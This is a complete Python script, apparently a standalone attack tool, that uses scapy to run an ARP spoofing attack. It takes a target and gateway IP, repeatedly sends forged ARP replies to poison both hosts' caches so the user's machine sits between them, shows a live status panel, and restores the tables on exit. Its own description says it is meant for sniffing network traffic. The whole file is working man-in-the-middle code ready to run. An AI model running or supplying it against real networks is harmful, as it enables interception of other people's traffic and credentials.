#!/usr/bin/python

import logging
import os
import time
import scapy.all as scapy
import argparse
from colorama import Fore, Style, init

init(autoreset=True)
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)

class ArpSpoofer:
    def __init__(self, target_ip, spoof_ip, interface):
        self.target_ip = target_ip
        self.spoof_ip = spoof_ip
        self.interface = interface
        self.packets_sent = 0

    def get_mac(self, ip):
        request = scapy.ARP(pdst=ip)
        broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
        final_packet = broadcast / request
        answer = scapy.srp(final_packet, iface=self.interface, timeout=2, verbose=False)[0]
        if not answer:
            raise RuntimeError(f"No ARP reply from {ip} — is the host up and reachable on interface {self.interface}?")
        return answer[0][1].hwsrc

    def spoof(self, target, spoofed):
        mac = self.get_mac(target)
        ether = scapy.Ether(dst=mac)
        packet = scapy.ARP(op=2, hwdst=mac, pdst=target, psrc=spoofed)
        scapy.sendp(ether / packet, iface=self.interface, verbose=False)
        self.packets_sent += 1

    def restore(self, dest_ip, source_ip):
        dest_mac = self.get_mac(dest_ip)
        source_mac = self.get_mac(source_ip)
        ether = scapy.Ether(dst=dest_mac)
        packet = scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac)
        scapy.sendp(ether / packet, iface=self.interface, verbose=False)

    def render_status(self, status="ACTIVE", status_color=Fore.GREEN):
        os.system("clear")
        W = Style.BRIGHT + Fore.WHITE
        sep = "═" * 42

        print(W + f"╔{sep}╗")
        header = f"  ARP SPOOF  —  {status}"
        print(W + "║" + status_color + Style.BRIGHT + f"{header:<42}" + W + "║")
        print(W + f"╠{sep}╣")

        rows = [
            ("Interface", self.interface),
            ("Target   ", self.target_ip),
            ("Gateway  ", self.spoof_ip),
            ("Packets  ", str(self.packets_sent)),
        ]
        for label, value in rows:
            content = f"  {label} : {value}"
            print(W + "║" + Fore.CYAN + f"{content:<42}" + W + "║")

        print(W + f"╚{sep}╝")
        print(Fore.RED + "\n  Press CTRL+C to stop and restore ARP tables.")

    def run(self):
        try:
            while True:
                self.spoof(self.target_ip, self.spoof_ip)
                self.spoof(self.spoof_ip, self.target_ip)
                self.render_status()
                time.sleep(1)
        except KeyboardInterrupt:
            self.render_status(status="RESTORING...", status_color=Fore.YELLOW)
            self.restore(self.target_ip, self.spoof_ip)
            self.restore(self.spoof_ip, self.target_ip)
            print(Fore.GREEN + Style.BRIGHT + "\n  [+] ARP tables restored.\n")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="ARP Spoofing Tool to sniff network traffic.")
    parser.add_argument("-t", "--target", required=True, help="Target IP address to spoof.")
    parser.add_argument("-s", "--spoof", required=True, help="Spoofed IP address (e.g., the gateway IP).")
    parser.add_argument("-i", "--interface", required=True, help="Network interface to use (e.g., eth0, wlan0).")

    args = parser.parse_args()

    spoofer = ArpSpoofer(target_ip=args.target, spoof_ip=args.spoof, interface=args.interface)
    spoofer.run()
